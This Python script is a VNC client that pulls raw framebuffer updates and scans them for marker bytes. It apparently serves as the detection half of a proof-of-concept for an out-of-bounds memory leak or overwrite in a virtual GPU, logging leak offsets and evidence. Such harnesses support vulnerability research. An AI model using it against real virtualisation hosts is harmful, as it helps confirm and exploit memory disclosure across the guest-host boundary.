import json
import os
import socket
import struct
import sys
import time

MARKER_LEAK = b"VGPUPWN!VGPU"
MARKER_OVERWRITE = b"ZRWZRWZRW"
SCAN_STEP = 16384


class ProtocolError(Exception):
    pass


class RfbClient:
    def __init__(self, host="127.0.0.1", port=5900, connect_timeout=60.0):
        self.host = host
        self.port = port
        self.sock = None
        self.buf = b""
        self.width = 0
        self.height = 0
        self.name = b""
        self.deadline_connect = time.time() + connect_timeout

    def connect(self):
        while time.time() < self.deadline_connect:
            try:
                s = socket.create_connection((self.host, self.port), timeout=5)
                self.sock = s
                break
            except OSError:
                time.sleep(0.5)
        if self.sock is None:
            raise ConnectionError("vnc port never opened")
        self.sock.settimeout(5)
        self._read_exact(12)
        self.sock.sendall(b"RFB 003.008\n")
        n = self._read_exact(1)[0]
        if n == 0:
            raise ProtocolError("no security types offered")
        types = self._read_exact(n)
        if 1 not in types:
            raise ProtocolError("security type None not offered: %r" % types)
        self.sock.sendall(b"\x01")
        result = struct.unpack(">I", self._read_exact(4))[0]
        if result != 0:
            raise ProtocolError("security handshake failed: %d" % result)
        self.sock.sendall(b"\x00")
        self.width, self.height = struct.unpack(">HH", self._read_exact(4))
        self._read_exact(16)
        name_len = struct.unpack(">I", self._read_exact(4))[0]
        self.name = self._read_exact(name_len)
        self.set_pixel_format()
        self.set_encodings([-224, -223, 0])
        return (self.width, self.height, self.name)

    def set_pixel_format(self):
        pf = struct.pack(">BBBBHHHBBB3s", 32, 24, 0, 1, 255, 255, 255, 16, 8, 0, b"\x00\x00\x00")
        self.sock.sendall(struct.pack(">B3x", 0) + pf)

    def set_encodings(self, encodings):
        body = b"".join(struct.pack(">i", e) for e in encodings)
        self.sock.sendall(struct.pack(">BxH", 2, len(encodings)) + body)

    def request_update(self):
        self.sock.sendall(struct.pack(">BBHHHH", 3, 0, 0, 0, self.width, self.height))

    def _read_exact(self, n):
        while len(self.buf) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise ConnectionError("vnc server closed")
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def pump_messages(self, timeout):
        deadline = time.time() + timeout
        updates = []
        while time.time() < deadline:
            try:
                self.sock.settimeout(max(0.05, deadline - time.time()))
                chunk = self.sock.recv(65536)
                if not chunk:
                    raise ConnectionError("vnc server closed")
                self.buf += chunk
            except socket.timeout:
                break
            while True:
                got = self._parse_one()
                if got is None:
                    break
                updates.append(got)
        return updates

    def _parse_one(self):
        if len(self.buf) < 1:
            return None
        mtype = self.buf[0]
        if mtype == 0:
            if len(self.buf) < 4:
                return None
            _t, _pad, nrects = struct.unpack(">BBH", self.buf[:4])
            pos = 4
            rects = []
            for _ in range(nrects):
                if len(self.buf) < pos + 12:
                    return None
                rx, ry, rw, rh, enc = struct.unpack(">HHHHi", self.buf[pos:pos + 12])
                pos += 12
                if enc == -224:
                    if len(self.buf) < pos + 16:
                        return None
                    pos += 16
                    self.width, self.height = rw, rh
                    rects.append(("resize", rx, ry, rw, rh))
                    continue
                if enc == -223:
                    self.width, self.height = rw, rh
                    rects.append(("resize", rx, ry, rw, rh))
                    continue
                if enc != 0:
                    raise ProtocolError("unexpected encoding %d" % enc)
                need = rw * rh * 4
                if len(self.buf) < pos + need:
                    return None
                rects.append(("raw", rx, ry, rw, rh, self.buf[pos:pos + need]))
                pos += need
            self.buf = self.buf[pos:]
            return ("update", rects)
        if mtype == 1:
            if len(self.buf) < 8:
                return None
            cut = struct.unpack(">I", self.buf[4:8])[0]
            if len(self.buf) < 8 + cut:
                return None
            self.buf = self.buf[8 + cut:]
            return ("cuttext",)
        if mtype == 2:
            if len(self.buf) < 4:
                return None
            self.buf = self.buf[4:]
            return ("bell",)
        raise ProtocolError("unknown server message type %d" % mtype)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def reconstruct_window(rects, size=SCAN_STEP + 1024):
    window = bytearray(size)
    for rect in rects:
        if rect[0] != "raw":
            continue
        payload = rect[5]
        base = rect[2] * 4 + rect[1] * 4
        if base + len(payload) <= size:
            window[base:base + len(payload)] = payload
        else:
            take = size - base
            if take > 0:
                window[base:base + take] = payload[:take]
    return window


def run_client(share, evidence, port, host, stop_event, max_seconds=80.0, wait_file=None):
    result = {
        "connected": False,
        "server_name": "",
        "initial_dims": None,
        "leak_found": False,
        "leak_offset": None,
        "leak_window": None,
        "overwrite_found": False,
        "overwrite_offset": None,
        "windows_seen": 0,
        "updates_seen": 0,
        "error": None,
    }
    client = None
    rect_stats = {"resize": 0, "raw": 0, "raw_bytes": 0}
    dims_history = []
    evidence_regions = []
    try:
        if wait_file:
            waited = 0.0
            while not os.path.exists(wait_file) and waited < 12.0 and not (stop_event and stop_event.is_set()):
                time.sleep(0.1)
                waited += 0.1
        client = RfbClient(host, port, connect_timeout=20.0)
        w, h, name = client.connect()
        result["connected"] = True
        result["server_name"] = name.decode("latin1", "replace")
        result["initial_dims"] = [w, h]
        deadline = time.time() + max_seconds
        seen_windows = set()
        evidence_regions = []
        leaked_regions = 0

        while time.time() < deadline and not (stop_event and stop_event.is_set()):
            client.request_update()
            updates = client.pump_messages(0.12)
            if not updates:
                continue
            for upd in updates:
                if upd[0] != "update":
                    continue
                rects = upd[1]
                result["updates_seen"] += 1
                dims = (client.width, client.height)
                if not dims_history or dims_history[-1] != dims:
                    dims_history.append(dims)
                for rect in rects:
                    if rect[0] == "resize":
                        rect_stats["resize"] += 1
                    else:
                        rect_stats["raw"] += 1
                        rect_stats["raw_bytes"] += len(rect[5])
                window = reconstruct_window(rects)
                pos = window.find(MARKER_OVERWRITE)
                if pos >= 4096:
                    result["leak_found"] = True
                    result["overwrite_found"] = True
                    result["leak_offset"] = pos
                    result["overwrite_offset"] = pos
                    leaked_regions += 1
                    evidence_regions.append(("oob", 0, pos, bytes(window[pos:pos + 64])))
                    write_share(share, "leak-pos.txt", pos)
            result["windows_seen"] = leaked_regions
            if result["leak_found"] and result["overwrite_found"]:
                break
            if not result["leak_found"] and result["updates_seen"] > 500:
                break
        result["rect_stats"] = rect_stats
        result["dims_history"] = dims_history

    except Exception as exc:
        result["error"] = "%s: %s" % (type(exc).__name__, exc)
    finally:
        if client is not None:
            try:
                client.close()
            except Exception:
                pass

    result["rect_stats"] = rect_stats
    result["dims_history"] = dims_history

    with open(evidence + ".bin", "wb") as f:
        for tag, k, off, blob in evidence_regions:
            f.write(("%s window=%d offset=%d\n" % (tag, k, off)).encode())
            f.write(blob.hex().encode() + b"\n")
            f.write(blob + b"\n")
    with open(evidence + ".json", "w") as f:
        json.dump(result, f, indent=2)
    return result


def read_scan_pos(share):
    try:
        with open(os.path.join(share, "scan-pos.txt")) as f:
            return int(f.read().strip())
    except (OSError, ValueError):
        return 0


def write_share(share, name, value):
    with open(os.path.join(share, name), "w") as f:
        f.write(str(value) + "\n")


def main():
    share = sys.argv[1]
    evidence = sys.argv[2]
    port = int(sys.argv[3]) if len(sys.argv) > 3 else 5900
    host = sys.argv[4] if len(sys.argv) > 4 else "127.0.0.1"
    result = run_client(share, evidence, port, host, None)
    print("VNC_RESULT " + json.dumps({
        "connected": result["connected"],
        "leak_found": result["leak_found"],
        "leak_offset": result["leak_offset"],
        "overwrite_found": result["overwrite_found"],
        "windows_seen": result["windows_seen"],
        "error": result["error"],
    }))


if __name__ == "__main__":
    main()
